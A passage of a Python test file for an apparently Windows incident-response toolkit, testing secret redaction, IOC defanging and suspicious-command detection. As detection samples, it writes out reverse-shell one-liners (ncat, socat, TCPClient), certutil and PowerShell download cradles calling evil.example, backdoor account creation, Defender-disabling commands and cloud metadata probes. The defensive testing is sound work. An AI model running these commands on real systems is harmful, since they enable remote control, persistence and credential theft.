    from file_defanger import extract_iocs, sanitize_forensic_text
    from process_sentinel import analyze_command_line, audit_persistence_file, decode_encoded_powershell

    # 1. Privacy & IOC extraction: dotted IP filenames vs 5-octet OID, --private-key, ], /home/ semicolon, hf_ underscore
    raw = (
        "dump_203.0.113.5.log oid=1.2.3.4.5 invalid=999.999.999.999 "
        "--private-key pkey44 [secret=sec77] /home/abdelrahman/ir;y hf_tok_1234567890"
    )
    cleaned = sanitize_forensic_text(raw)
    assert "203.0.113.5" not in cleaned
    assert "dump_[REDACTED-IP].log" in cleaned
    assert "1.2.3.4.5" in cleaned
    assert "pkey44" not in cleaned and "sec77" not in cleaned
    assert "[secret=[REDACTED]]" in cleaned
    assert "/home/[REDACTED-USER]/ir;y" in cleaned
    assert "hf_tok_1234567890" not in cleaned

    iocs = extract_iocs("dump_203.0.113.5.log 1.2.3.4.5 999.999.999.999", defang=False)
    assert iocs["ipv4"] == ["203.0.113.5"]

    # 2. PowerShell -ec abbreviation detection + BOM persistence file loading
    payload_b64 = base64.b64encode("Invoke-WebRequest http://example.org".encode("utf-16-le")).decode("ascii")
    flagged, reasons = analyze_command_line(f"powershell -ec {payload_b64}")
    assert flagged is True and "encoded_powershell" in reasons
    assert "Invoke-WebRequest" in (decode_encoded_powershell(f"powershell -ec {payload_b64}") or "")

    bom_pers = tmp_path / "bom_pers.json"
    bom_pers.write_bytes(json.dumps([{"Name": "مهمة", "Location": "Run", "Command": "notepad.exe"}], ensure_ascii=False).encode("utf-8-sig"))
    pers_res = audit_persistence_file(str(bom_pers))
    assert pers_res["total_entries"] == 1
    assert pers_res["entries"][0]["Name"] == "مهمة"

    # 3. Security Events 4719/4722/4756 & BOM event log + non-escaped Arabic JSON CLI output
    bom_events = tmp_path / "bom_events.json"
    bom_events.write_bytes(
        json.dumps(
            [
                {"Id": 4719, "Message": "تغيير سياسة التدقيق 203.0.113.9"},
                {"Id": 4756, "Message": "إضافة مستخدم إلى المجموعة العامة"},
            ],
            ensure_ascii=False,
        ).encode("utf-8-sig")
    )
    ev_res = audit_event_file(str(bom_events))
    assert ev_res["severity_counts"]["CRITICAL"] >= 1
    assert ev_res["severity_counts"]["HIGH"] >= 1

    out_json = tmp_path / "events_out.json"
    proc = subprocess.run(
        [sys.executable, str(ROOT / "main.py"), "--analyze-events", str(bom_events), "--json", "--out", str(out_json)],
        capture_output=True,
        text=True,
        encoding="utf-8",
        timeout=10,
    )
    assert proc.returncode == 0
    saved = out_json.read_text(encoding="utf-8")
    assert "تغيير سياسة التدقيق" in saved
    assert "203.0.113.9" not in saved


def test_cycle271_backtick_escape_bypass_bom_defense_unavailable_md_and_json_privacy():
    import base64
    from event_auditor import _parse_event_file_text, get_critical_ir_events
    from file_defanger import sanitize_forensic_text
    from main import format_forensic_markdown
    from process_sentinel import analyze_command_line, normalize_obfuscated_command, scan_startup_persistence
    from system_hardening import audit_host_defense

    # 1. PowerShell backtick-escape evasion inside flags/identifiers (-e`n`c, certu`t`il, i`n`voke)
    raw_b64 = base64.b64encode("Invoke-WebRequest http://example.org/payload".encode("utf-16-le")).decode("ascii")
    evade_cmd = f"p`o`w`e`r`s`h`e`l`l -NoP -W Hidden -e`n`c {raw_b64}"
    norm = normalize_obfuscated_command(evade_cmd)
    assert "powershell -NoP -W Hidden -enc " in norm
    flagged, reasons = analyze_command_line(evade_cmd)
    assert flagged is True
    assert "obfuscated:encoded_powershell" in reasons
    assert "decoded:download_cradle" in reasons

    # 2. UTF-8 BOM handling in PowerShell JSON telemetry & direct event log text parser
    bom_pers_json = "\ufeff" + json.dumps([{"Name": "CleanItem", "Location": "Run", "Command": "notepad.exe"}])
    pers_res = scan_startup_persistence(timeout=True, runner=lambda *a, **kw: bom_pers_json)
    assert pers_res["audit_status"] == "ok"
    assert pers_res["total_entries"] == 1

    bom_def_json = "\ufeff" + json.dumps({"AntivirusEnabled": True, "RealTimeProtection": True, "FirewallDomain": True, "FirewallPrivate": True, "FirewallPublic": True})
    def_res = audit_host_defense(timeout=True, runner=lambda *a, **kw: bom_def_json)
    assert def_res["audit_status"] == "ok"

    assert len(_parse_event_file_text('\ufeff[{"Id": 4625, "Message": "Fail"}]')) == 1
    assert isinstance(get_critical_ir_events(event_ids=[True, "bad"], max_events=5), list)

    # 3. Markdown report handles unavailable defense posture honestly without '/100'
    unavail = audit_host_defense(runner=lambda *a, **kw: (_ for _ in ()).throw(RuntimeError("Access denied from 203.0.113.8")))
    md = format_forensic_markdown("IR Audit", {"host_defense": unavail})
    assert "Unavailable" in md or "`unavailable`" in md
    assert "`/100`" not in md
    assert "[REDACTED-IP]" in md
    assert "203.0.113.8" not in md

    # 4. JSON forensic text redaction preserves valid JSON & is idempotent
    raw_json = json.dumps(
        {
            "win": r"C:\Users\abdelrahman\ir.log",
            "nix": "/home/abdelrahman/logs",
            "sg": "SG.PrefixToken123456.s4",
            "cfg": "token=secret_val_99",
            "peer": "198.51.100.33",
        }
    )
    once = sanitize_forensic_text(raw_json, redact_public_ips=True)
    twice = sanitize_forensic_text(once, redact_public_ips=True)
    assert once == twice
    parsed = json.loads(once)
    assert parsed["win"] == r"C:\Users\[REDACTED-USER]\ir.log"
    assert parsed["nix"] == "/home/[REDACTED-USER]/logs"
    assert parsed["sg"] == "[REDACTED]"
    assert parsed["cfg"] == "token=[REDACTED]"
    assert parsed["peer"] == "[REDACTED-IP]"








def test_cycle294_uri_url_parens_limit_overflow_cmd_evasion_and_ir_events(tmp_path):
    import base64
    from event_auditor import _clamp_event_timeout, analyze_security_events, clamp_event_limit
    from file_defanger import defang_indicator, extract_iocs, refang_indicator, sanitize_forensic_text
    from process_sentinel import analyze_command_line, clamp_process_limit, normalize_obfuscated_command

    # 1. Extended Windows URI schemes, balanced/trailing URL punct trim, ')' boundary privacy, and 8-char SG.
    for uri in ("ms-officecmd:/ofv|u|https://evil.example/doc", "mhtml:https://evil.example/a.mht", "search:query=a"):
        defanged = defang_indicator(uri)
        assert defanged != uri
        assert refang_indicator(defanged) == uri

    ioc_text = (
        "ref=(https://evil.example/drop.exe), "
        "wiki=https://en.wikipedia.org/wiki/Security_(computing), "
        "uri=ms-officecmd://ofv/x"
    )
    iocs = extract_iocs(ioc_text, defang=False)
    assert "https://evil.example/drop.exe" in iocs["urls"]
    assert "https://en.wikipedia.org/wiki/Security_(computing)" in iocs["urls"]
    assert "ms-officecmd://ofv/x" in iocs["urls"]

    paren_sample = r"(C:\Users\abdelrahman\ir.log) (/home/abdelrahman/ir.log) (token=secret_val_99) SG.abcdefgh.ijkl"
    paren_clean = sanitize_forensic_text(paren_sample)
    assert r"(C:\Users\[REDACTED-USER]\ir.log)" in paren_clean
    assert "(/home/[REDACTED-USER]/ir.log)" in paren_clean
    assert "(token=[REDACTED])" in paren_clean
    assert "SG.abcdefgh.ijkl" not in paren_clean

    # 2. Numeric clamp overflow/bool guards & CMD empty-quote deobfuscation / tunneling / WinDefend tamper
    for bad in (True, False, float("inf"), float("-inf"), float("nan")):
        assert clamp_process_limit(bad) == 15
        assert clamp_event_limit(bad) == 10
        assert _clamp_event_timeout(bad) == 15
    assert _clamp_event_timeout(999) == 120

    quote_obf = "c\"\"e\"\"r\"\"t\"\"u\"\"t\"\"i\"\"l -u''r''l''c''a''c''h''e -f https://evil.example/bin"
    assert "certutil -urlcache" in normalize_obfuscated_command(quote_obf)
    q_flagged, q_reasons = analyze_command_line(quote_obf)
    assert q_flagged is True and "obfuscated:lolbin_abuse" in q_reasons

    enc_b64 = base64.b64encode("Invoke-Expression 'x'".encode("utf-16-le")).decode("ascii")
    e_flagged, e_reasons = analyze_command_line(f"powershell -EncodedCommand={enc_b64}")
    assert e_flagged is True and "encoded_powershell" in e_reasons

    t_flagged, t_reasons = analyze_command_line("netsh interface portproxy add v4tov4 listenport=8443 connectport=443")
    assert t_flagged is True and "network_tunneling" in t_reasons
    w_flagged, w_reasons = analyze_command_line("sc.exe stop WinDefend")
    assert w_flagged is True and "defender_tamper" in w_reasons

    # 3. High-signal IR Event IDs (1100, 7040, 4702, 4726, 4740)
    ev_report = analyze_security_events([
        {"Id": 1100, "Message": "Event logging service shut down"},
        {"Id": 7040, "Message": "WinDefend start type changed from auto to disabled"},
        {"Id": 4702, "Message": "Scheduled task updated"},
        {"Id": 4726, "Message": "User account deleted"},
        {"Id": 4740, "Message": "Account locked out"},
    ])
    alert_ids = {a["event_id"] for a in ev_report["alerts"]}
    assert {1100, 7040, 4702, 4726, 4740}.issubset(alert_ids)
    assert ev_report["severity_counts"]["CRITICAL"] == 1

    # 4. CLI handles empty --analyze-cmd offline without falling into host audit, and --defang honors --out
    empty_cmd = subprocess.run(
        [sys.executable, str(ROOT / "main.py"), "--analyze-cmd", "", "--json"],
        capture_output=True,
        text=True,
        encoding="utf-8",
        timeout=10,
    )
    assert empty_cmd.returncode == 0
    empty_data = json.loads(empty_cmd.stdout)
    assert empty_data["flagged"] is False
    assert "host_defense" not in empty_data

    defang_out = tmp_path / "defang.json"
    defang_cli = subprocess.run(
        [sys.executable, str(ROOT / "main.py"), "--defang", "ms-officecmd:https://evil.example/doc", "--json", "--out", str(defang_out)],
        capture_output=True,
        text=True,
        encoding="utf-8",
        timeout=10,
    )
    assert defang_cli.returncode == 0
    assert defang_out.is_file()
    assert "hxxps://" in json.loads(defang_out.read_text(encoding="utf-8"))["defanged"]


def test_cycle318_privacy_0_8_query_at_symlink_atomic_io_pid_none_evtx_and_network_protection(
    monkeypatch, tmp_path
):
    import pytest
    import main
    import event_auditor
    import process_sentinel
    from file_defanger import (
        atomic_write_text,
        is_local_ip,
        is_symlink_or_reparse,
        sanitize_forensic_text,
        validate_safe_input_path,
    )
    from system_hardening import audit_host_defense, evaluate_defense_posture

    # 1. 0.0.0.0/8 treated as local & _USERINFO_RE stops at ?/#
    assert is_local_ip("0.0.0.1") is True
    q_url = "https://example.org/cb?next=mailto:alice@example.org#frag"
    assert sanitize_forensic_text(q_url) == q_url
    cred_url = sanitize_forensic_text("https://admin:Secret99@203.0.113.5/app")
    assert cred_url == "https://[REDACTED]@[REDACTED-IP]/app"

    # 2. Symlink/NTFS-reparse checks (islink-first) & atomic writes
    dangling_link = tmp_path / "dangling.json"
    monkeypatch.setattr("file_defanger.os.path.islink", lambda p: str(p) == str(dangling_link))
    assert is_symlink_or_reparse(dangling_link) is True
    with pytest.raises(ValueError):
        validate_safe_input_path(dangling_link)
    with pytest.raises(ValueError):
        atomic_write_text(dangling_link, "blocked")
    with pytest.raises(ValueError):
        validate_safe_input_path("bad\tpath.json")

    monkeypatch.setattr("file_defanger.os.path.islink", lambda p: False)
    ok_out = tmp_path / "safe_report.md"
    atomic_write_text(ok_out, "hello atomic")
    assert ok_out.read_text(encoding="utf-8") == "hello atomic"
    assert not list(tmp_path.glob(".wft_*.tmp"))

    # 3. process_sentinel handles null items, None PID, NaN MemoryMB, and Name IP scrubbing
    mock_ps = json.dumps([
        None,
        {"PID": None, "Name": "agent_203.0.113.77.exe", "CommandLine": "ok", "MemoryMB": float("nan") if False else "NaN"},
    ])
    monkeypatch.setattr(process_sentinel.subprocess, "check_output", lambda *a, **kw: mock_ps)
    procs = process_sentinel.scan_active_processes(limit=5)
    assert len(procs) == 1
    assert procs[0]["Name"] == "agent_[REDACTED-IP].exe"
    assert procs[0]["MemoryMB"] == 0.0

    # CLI console format handles PID=None without TypeError and scrubs Name
    monkeypatch.setattr(main, "scan_active_processes", lambda _limit=15: procs)
    monkeypatch.setattr(sys, "argv", ["main.py", "--processes"])
    assert main.main() == 0

    # 4. event_auditor nested EVTX System.EventID, null entry resilience, and symlink guard
    evtx_ev = {"System": {"EventID": {"#text": "1102"}}, "Message": "Log cleared on 203.0.113.9"}
    ev_triage = event_auditor.analyze_security_events([evtx_ev])
    assert ev_triage["severity_counts"]["CRITICAL"] == 1
    assert "203.0.113.9" not in ev_triage["alerts"][0]["message"]

    monkeypatch.setattr(
        event_auditor.subprocess,
        "check_output",
        lambda *a, **kw: json.dumps([None, {"TimeCreated": "2026-12-07 10:00:00", "Message": "Bad logon from 203.0.113.8"}]),
    )
    failed = event_auditor.get_recent_failed_logons(5)
    assert len(failed) == 1
    assert failed[0]["Id"] == 4625
    assert "203.0.113.8" not in failed[0]["Message"]

    # 5. system_hardening NetworkProtectionEnabled + NaN guards
    posture = evaluate_defense_posture({
        "AntivirusEnabled": True,
        "RealTimeProtection": True,
        "SignatureAgeDays": float("nan"),
        "FirewallDomain": True,
        "FirewallPrivate": True,
        "FirewallPublic": True,
        "NetworkProtectionEnabled": False,
    })
    assert posture["signature_fresh"] is False
    assert any("EnableNetworkProtection" in r for r in posture["recommendations"])

    def_res = audit_host_defense(
        timeout=float("nan"),
        runner=lambda *a, **kw: json.dumps({
            "AntivirusEnabled": True,
            "RealTimeProtection": True,
            "FirewallDomain": True,
            "FirewallPrivate": True,
            "FirewallPublic": True,
            "NetworkProtectionEnabled": False,
        }),
    )
    assert def_res["audit_status"] == "ok"
    assert any("EnableNetworkProtection" in r for r in def_res["recommendations"])

    # 6. CLI --out symlink protection & --extract-file symlink rejection
    monkeypatch.setattr("file_defanger.os.path.islink", lambda p: str(p) == str(dangling_link))
    assert main._write_output_file(str(dangling_link), "x") is False
    monkeypatch.setattr(sys, "argv", ["main.py", "--extract-file", str(dangling_link)])
    assert main.main() == 1


def test_cycle346_nonnumeric_port_reparse_tag_precision_size_cap_fsync_and_cli_persistence_sanitization(tmp_path, monkeypatch, capsys):
    import stat
    import pytest
    import file_defanger
    import main

    # 1. nonnumeric port credentials, extended secret keys & non-string handling
    raw = (
        "nonnumeric port: 'mailPass99@smtp.example.org' "
        "x-auth-token: xaSec11 session_token=stSec22 id_token=idSec33 csrf_token=csSec44 "
        "proxy_password=pxSec55 smtp_pass=smSec66 db_password=dbSec77"
    )
    cleaned = file_defanger.sanitize_forensic_text(raw)
    assert cleaned == file_defanger.sanitize_forensic_text(cleaned)
    for secret in ("mailPass99", "xaSec11", "stSec22", "idSec33", "csSec44", "pxSec55", "smSec66", "dbSec77"):
        assert secret not in cleaned
    assert "nonnumeric port: '[REDACTED]@smtp.example.org'" in cleaned
    assert file_defanger.sanitize_forensic_text(None) == ""
    assert file_defanger.sanitize_forensic_text(500) == "500"

    # 2. NTFS reparse tag precision: OneDrive tag 0x9000101A allowed; mount point 0xA0000003 blocked
    class _FakeStat:
        def __init__(self, attrs, tag):
            self.st_mode = stat.S_IFDIR | 0o755
            self.st_file_attributes = attrs
            self.st_reparse_tag = tag

    onedrive_dir = tmp_path / "OneDriveDir"
    onedrive_dir.mkdir()
    junction_dir = tmp_path / "JunctionDir"
    junction_dir.mkdir()
    with monkeypatch.context() as m:
        m.setattr(file_defanger.os, "lstat", lambda p: _FakeStat(0x400, 0x9000101A))
        assert file_defanger.is_symlink_or_reparse(onedrive_dir) is False
        m.setattr(file_defanger.os, "lstat", lambda p: _FakeStat(0x400, 0xA0000003))
        assert file_defanger.is_symlink_or_reparse(junction_dir) is True

    # 3. Ancestor directory symlink protection & dynamic max_bytes cap
    grandparent = tmp_path / "gp"
    nested_dir = grandparent / "sub"
    nested_dir.mkdir(parents=True)
    nested_file = nested_dir / "event.json"
    nested_file.write_text("{}", encoding="utf-8")
    with monkeypatch.context() as m:
        m.setattr(file_defanger, "is_symlink_or_reparse", lambda p: Path(str(p)) == grandparent)
        with pytest.raises(ValueError, match="ancestor directory"):
            file_defanger.validate_safe_input_path(nested_file)

    big_file = tmp_path / "big.log"
    big_file.write_text("0123456789" * 5, encoding="utf-8")
    monkeypatch.setattr(file_defanger, "_MAX_FORENSIC_FILE_BYTES", 10)
    with pytest.raises(ValueError, match="exceeds size cap"):
        file_defanger.validate_safe_input_path(big_file)
    monkeypatch.setattr(file_defanger, "_MAX_FORENSIC_FILE_BYTES", 64 * 1024 * 1024)

    # 4. Atomic write flushes + fsyncs without leaving temp files
    out_file = tmp_path / "safe.txt"
    file_defanger.atomic_write_text(out_file, "ok")
    assert out_file.read_text(encoding="utf-8") == "ok"
    assert not list(tmp_path.glob(".wft_*.tmp"))

    # 5. CLI --persistence plain-text console redacts usernames and public IPs
    monkeypatch.setattr(
        main,
        "scan_startup_persistence",
        lambda: {
            "total_entries": 1,
            "flagged_count": 1,
            "entries": [{
                "Flagged": True,
                "Severity": "HIGH",
                "Name": r"C:\Users\abdelrahman\evil.bat",
                "Location": r"C:\Users\abdelrahman\AppData\Roaming\Startup",
                "Reasons": ["Remote 203.0.113.55 callback"],
            }],
        },
    )
    monkeypatch.setattr(sys, "argv", ["main.py", "--persistence"])
    assert main.main() == 0
    captured = capsys.readouterr().out
    assert "abdelrahman" not in captured
    assert "203.0.113.55" not in captured
    assert "[REDACTED-USER]" in captured
    assert "[REDACTED-IP]" in captured


def test_cycle_368_csrf_non_str_guards_and_expanded_persistence_revshell_detection() -> None:
    """Verify X-CSRF-Token redaction, non-str input safety, and expanded service/account/reverse-shell rules."""
    import file_defanger
    import process_sentinel

    # 1. X-CSRF-Token & x_csrf_token scrubbing + non-str input guards across defanger/IP checks
    scrubbed = file_defanger.sanitize_forensic_text("X-CSRF-Token: csrf_forensics1 | x_csrf_token=csrf_kv2 | 198.51.100.33")
    assert "csrf_forensics1" not in scrubbed
    assert "csrf_kv2" not in scrubbed
    assert "198.51.100.33" not in scrubbed
    assert "[REDACTED-IP]" in scrubbed
    assert file_defanger.is_local_ip(None) is False  # type: ignore[arg-type]
    assert file_defanger.is_local_ip(123) is False  # type: ignore[arg-type]
    assert file_defanger.defang_indicator(None) == ""  # type: ignore[arg-type]
    assert file_defanger.refang_indicator(None) == ""  # type: ignore[arg-type]
    assert file_defanger.extract_iocs(None) == {"urls": [], "ipv4": [], "emails": [], "sha256": []}  # type: ignore[arg-type]

    # 2. Persistence rules catch net user /add, net localgroup administrators /add & sc create binPath=
    for pers_cmd in (
        "cmd.exe /c net user backdoor Pass123! /add",
        "net localgroup administrators backdoor /add",
        r"sc.exe create EvilSvc binPath= C:\ProgramData\svc.exe",
    ):
        flagged, reasons = process_sentinel.analyze_command_line(pers_cmd)
        assert flagged is True
        assert "persistence_command" in reasons

    # 3. Network tunneling catches ncat -e / socat EXEC / TCPClient reverse shells & handles non-str cleanly
    for rev_cmd in (
        "ncat.exe 198.51.100.2 4444 -e cmd.exe",
        "socat TCP:198.51.100.2:4444 EXEC:/bin/sh",
        "powershell -c New-Object Net.Sockets.TCPClient('198.51.100.2',443)",
    ):
        flagged, reasons = process_sentinel.analyze_command_line(rev_cmd)
        assert flagged is True
        assert "network_tunneling" in reasons

    assert process_sentinel.analyze_command_line(123) == (False, [])  # type: ignore[arg-type]
    assert process_sentinel.decode_encoded_powershell(123) is None  # type: ignore[arg-type]


def test_cycle_382_zone_ipv6_xsrf_whitespace_ip_and_cloud_metadata_probe_rule() -> None:
    """Verify %zone IPv6 + XSRF/csrftoken redaction, whitespace local-IP normalization, and cloud_metadata_probe DFIR rule."""
    import file_defanger
    import process_sentinel

    # 1. Scoped %zone IPv6 + X-XSRF-Token/csrftoken redaction + whitespace local IP handling
    assert file_defanger.is_local_ip("   ") is False
    assert file_defanger.is_local_ip(" [fe80::1%eth0] ") is True
    raw = "peer=[2001:db8::1%eth0] bare=2001:db8::2%wlan0 lan=[fe80::1%eth0] X-XSRF-Token: xsrf99 csrftoken=csrfCookie7 x_xsrf_token=xsrfKv5"
    once = file_defanger.sanitize_forensic_text(raw, redact_public_ips=True)
    assert "2001:db8::1" not in once and "2001:db8::2" not in once
    assert "[[REDACTED-IP]" not in once
    assert "[fe80::1%eth0]" in once
    for secret in ("xsrf99", "csrfCookie7", "xsrfKv5"):
        assert secret not in once
    assert "[REDACTED-IP]" in once
    assert file_defanger.sanitize_forensic_text(once, redact_public_ips=True) == once

    # 2. cloud_metadata_probe flags IMDS credential theft probes in CLI commands & escalates persistence triage to HIGH
    for cmd in (
        "powershell -c Invoke-RestMethod http://168.63.129.16/machine/?comp=goalstate",
        "curl.exe -s http://192.0.0.192/opc/v2/instance/",
        "curl http://metadata.azure.internal/metadata/instance",
        "iwr http://metadata.tencentyun.com/latest/meta-data/",
    ):
        flagged, reasons = process_sentinel.analyze_command_line(cmd)
        assert flagged is True
        assert "cloud_metadata_probe" in reasons

    pers = process_sentinel.audit_persistence_records(
        [{"Name": "ImdsTask", "Location": r"Task:\ImdsTask", "Command": "powershell -c iwr http://192.0.0.192/opc/v2/instance/"}]
    )
    assert pers["flagged_count"] == 1
    assert pers["entries"][0]["Severity"] == "HIGH"
    assert "cloud_metadata_probe" in pers["entries"][0]["Reasons"]


def test_cycle_405_apikey_stat_guard_encoded_ps_and_non_dict_hardening(tmp_path, monkeypatch) -> None:
    """Verify ApiKey/Api-Key scrubbing, non-st_mode lstat guard, -encoded PS flag detection, and non-dict hardening."""
    from types import SimpleNamespace
    import file_defanger
    import process_sentinel
    import system_hardening

    sample = (
        "Authorization: ApiKey Secret~Key_987654 "
        "Proxy-Authorization: Api-Key Proxy~Secret_1234 "
        "standalone ApiKey standAlone~Key12345 "
        "--api-key cliSecret99"
    )
    once = file_defanger.sanitize_forensic_text(sample, redact_public_ips=True)
    assert once == file_defanger.sanitize_forensic_text(once, redact_public_ips=True)
    for leak in ("Secret~Key_987654", "Proxy~Secret_1234", "standAlone~Key12345", "cliSecret99"):
        assert leak not in once
    assert "--api-key [REDACTED]" in once

    probe = tmp_path / "probe.txt"
    probe.write_text("ok", encoding="utf-8")
    with monkeypatch.context() as mp:
        mp.setattr(file_defanger.os.path, "islink", lambda _p: False)
        mp.setattr(file_defanger.os, "lstat", lambda _p: SimpleNamespace(st_file_attributes=0))
        assert file_defanger.is_symlink_or_reparse(probe) is False

    flagged, reasons = process_sentinel.analyze_command_line("powershell.exe -encoded UwB0AGEAcgB0AA==")
    assert flagged is True
    assert "encoded_powershell" in reasons
    assert process_sentinel.audit_persistence_records(None)["flagged_count"] == 0  # type: ignore[arg-type]

    non_dict_posture = system_hardening.evaluate_defense_posture(None)  # type: ignore[arg-type]
    assert non_dict_posture["audit_status"] == "unavailable"
    assert non_dict_posture["hardening_grade"] == "UNKNOWN"


def test_cycle_430_cli_flags_non_secret_fail_closed_toctou_and_bounded_reads(
    tmp_path, monkeypatch
) -> None:
    """Verify (?<!-) CLI guards, non-secret safety, fail-closed symlinks, TOCTOU, and bounded artifact reads."""
    import stat
    from types import SimpleNamespace
    import pytest
    import event_auditor
    import file_defanger as fd
    import main
    import process_sentinel

    sample = (
        "token=ApiKey Secret~Key_1234 "
        "--token Secret~Key_1234 "
        "-api-key singleHyphen99 "
        "note=the apikey is missing "
        "non-secret value"
    )
    once = fd.sanitize_forensic_text(sample, redact_public_ips=True)
    assert once == fd.sanitize_forensic_text(once, redact_public_ips=True)
    for leak in ("Secret~Key_1234", "singleHyphen99"):
        assert leak not in once
    assert "token=ApiKey [REDACTED]" in once
    assert "--token [REDACTED]" in once
    assert "-api-key [REDACTED]" in once
    assert "the apikey is missing" in once
    assert "non-secret value" in once

    for bad_path in (None, "", "   ", "bad\x01path.json"):
        assert fd.is_symlink_or_reparse(bad_path) is True
        assert fd.has_symlink_or_reparse_ancestor(bad_path) is True

    with monkeypatch.context() as mp:
        def _perm(_p):
            raise PermissionError("blocked")

        mp.setattr(fd.os.path, "islink", lambda _p: False)
        mp.setattr(fd.os, "lstat", _perm)
        assert fd.is_symlink_or_reparse(tmp_path / "perm.json") is True

    out_file = tmp_path / "race.json"
    with monkeypatch.context() as mp:
        calls = {"n": 0}
        orig_anc = fd.has_symlink_or_reparse_ancestor

        def _flip_ancestor(p):
            if str(p) == str(out_file):
                calls["n"] += 1
                if calls["n"] >= 3:
                    return True
            return orig_anc(p)

        mp.setattr(fd, "has_symlink_or_reparse_ancestor", _flip_ancestor)
        with pytest.raises(ValueError, match="symlink or reparse"):
            fd.atomic_write_text(out_file, "blocked")
    assert not out_file.exists()
    assert list(tmp_path.glob(".wft_*.tmp")) == []

    sample_file = tmp_path / "artifact.json"
    fd.atomic_write_text(sample_file, '[{"Id": 4625, "Message": "Logon failure 203.0.113.5"}]')
    assert "4625" in fd.read_safe_text_file(sample_file, max_bytes=256)
    with pytest.raises(ValueError, match="size cap"):
        fd.read_safe_text_file(sample_file, max_bytes=4)

    with monkeypatch.context() as mp:
        mp.setattr(fd.os.path, "lexists", lambda _p: True)
        mp.setattr(fd.os.path, "islink", lambda _p: False)
        mp.setattr(
            fd.os,
            "lstat",
            lambda _p: SimpleNamespace(st_mode=stat.S_IFIFO | 0o600, st_file_attributes=0, st_size=0),
        )
        with pytest.raises(ValueError, match="non-regular"):
            fd.read_safe_text_file(sample_file, max_bytes=256)
        with pytest.raises(ValueError, match="non-regular"):
            event_auditor.audit_event_file(str(sample_file))
        with pytest.raises(ValueError, match="non-regular"):
            process_sentinel.audit_persistence_file(str(sample_file))
        mp.setattr(main.sys, "argv", ["main.py", "--extract-file", str(sample_file)])
        assert main.main() == 1


def test_cycle_452_hyphen_bearer_fspath_toctou_defender_registry_sig_and_event_sanitization(
    tmp_path, monkeypatch
) -> None:
    """Verify hyphenated Bearer nodeIDs, fail-closed os.fspath/TOCTOU, Defender reg tampering, compromised signatures, and event metadata scrubbing."""
    import json
    import stat
    from types import SimpleNamespace
    import pytest
    import event_auditor
    import file_defanger as fd
    import process_sentinel as ps

    # 1. Hyphenated Bearer nodeIDs scrubbed while compound prose stays intact
    sample = (
        "node[foo-Bearer tokNode88] "
        "[203.0.113.55-Bearer tokSecret77] "
        "non-bearer header non-bearer check-up non-secret value post-token summary"
    )
    once = fd.sanitize_forensic_text(sample, redact_public_ips=True)
    assert once == fd.sanitize_forensic_text(once, redact_public_ips=True)
    for leak in ("tokNode88", "tokSecret77", "203.0.113.55"):
        assert leak not in once
    assert "node[foo-Bearer [REDACTED]]" in once
    assert "[[REDACTED-IP]-Bearer [REDACTED]]" in once
    for prose in ("non-bearer header", "non-bearer check-up", "non-secret value", "post-token summary"):
        assert prose in once

    # 2. Strict os.fspath fail-closed checks + (st_dev, st_ino) TOCTOU swap detection
    for bad_obj in (None, 123, object(), "", "   ", "bad\x00artifact"):
        assert fd.is_symlink_or_reparse(bad_obj) is True  # type: ignore[arg-type]
        assert fd.has_symlink_or_reparse_ancestor(bad_obj) is True  # type: ignore[arg-type]
        with pytest.raises(ValueError):
            fd.validate_safe_input_path(bad_obj)  # type: ignore[arg-type]
        with pytest.raises(ValueError):
            fd.atomic_write_text(bad_obj, "x")  # type: ignore[arg-type]

    target = tmp_path / "toctou.json"
    fd.atomic_write_text(target, '[{"Id": 4625, "Message": "ok"}]')
    with monkeypatch.context() as mp:
        mp.setattr(fd.os.path, "lexists", lambda _p: True)
        mp.setattr(fd.os.path, "islink", lambda _p: False)
        mp.setattr(
            fd.os,
            "lstat",
            lambda _p: SimpleNamespace(
                st_mode=stat.S_IFREG | 0o600,
                st_file_attributes=0,
                st_size=12,
                st_dev=999999,
                st_ino=888888,
            ),
        )
        with pytest.raises(ValueError, match="TOCTOU"):
            fd.read_safe_text_file(target, max_bytes=256)

    # 3. Registry Defender tamper detection + compromised binary signature outside Temp/Public
    flagged_reg, reasons_reg = ps.analyze_command_line(
        r'reg add "HKLM\SOFTWARE\Policies\Microsoft\Windows Defender\Real-Time Protection" /v DisableRealtimeMonitoring /d 1 /f'
    )
    assert flagged_reg is True
    assert "defender_tamper" in reasons_reg

    pers = ps.audit_persistence_records(
        [
            {
                "Name": "ModifiedSvc",
                "Location": r"HKLM:\Software\Microsoft\Windows\CurrentVersion\Run",
                "Command": r"C:\Program Files\Custom\helper.exe --bg",
                "SignatureStatus": "HashMismatch",
            },
            {
                "Name": "BenignDevScript",
                "Location": r"HKCU:\Software\Microsoft\Windows\CurrentVersion\Run",
                "Command": r"C:\Tools\sync.exe --quiet",
                "SignatureStatus": "Unsigned",
            },
        ]
    )
    assert pers["flagged_count"] == 1
    assert pers["entries"][0]["Name"] == "ModifiedSvc"
    assert pers["entries"][0]["Severity"] == "HIGH"
    assert "untrusted_signature:hashmismatch" in pers["entries"][0]["Reasons"]

    # 4. Event timestamp & LogName metadata sanitization across analyze_security_events and get_critical_ir_events
    ev_report = event_auditor.analyze_security_events(
        [
            {
                "Id": 1102,
                "TimeCreated": r"2026-12-08 C:\Users\abdelrahman\logs 198.51.100.44",
                "Message": "Log cleared token=mySecret99",
            }
        ]
    )
    ts = ev_report["alerts"][0]["timestamp"]
    assert "abdelrahman" not in ts and "198.51.100.44" not in ts
    assert "[REDACTED-USER]" in ts and "[REDACTED-IP]" in ts

    with monkeypatch.context() as mp:
        mp.setattr(
            event_auditor.subprocess,
            "check_output",
            lambda *a, **kw: json.dumps(
                [
                    {
                        "TimeCreated": "2026-12-08 203.0.113.8",
                        "Id": 7045,
                        "LogName": r"C:\Users\abdelrahman\Security",
                        "Message": "Service created --api-key secKey99",
                    }
                ]
            ),
        )
        ir = event_auditor.get_critical_ir_events()
    assert len(ir) == 1
    assert "203.0.113.8" not in ir[0]["TimeCreated"] and "[REDACTED-IP]" in ir[0]["TimeCreated"]
    assert "abdelrahman" not in ir[0]["LogName"] and "[REDACTED-USER]" in ir[0]["LogName"]
    assert "secKey99" not in ir[0]["Message"]


def test_cycle_469_non_secret_kv_lolbin_defender_events_and_cli_defang_redact() -> None:
    """Verify hyphenated non-secret KV safety, LOLBIN/Defender rules, Event IDs 5010/5012/1117/4657, and CLI --defang/--refang scrubbing."""
    import json
    import subprocess
    import sys
    import event_auditor
    import file_defanger as fd
    import process_sentinel as ps

    # 1. Non-secret hyphenated KV tokens stay intact while real/app hyphenated secrets redact
    sample = (
        "non-secret=keepme non-token=safe non-password=keep non-auth=ok "
        "api-key read-only mode "
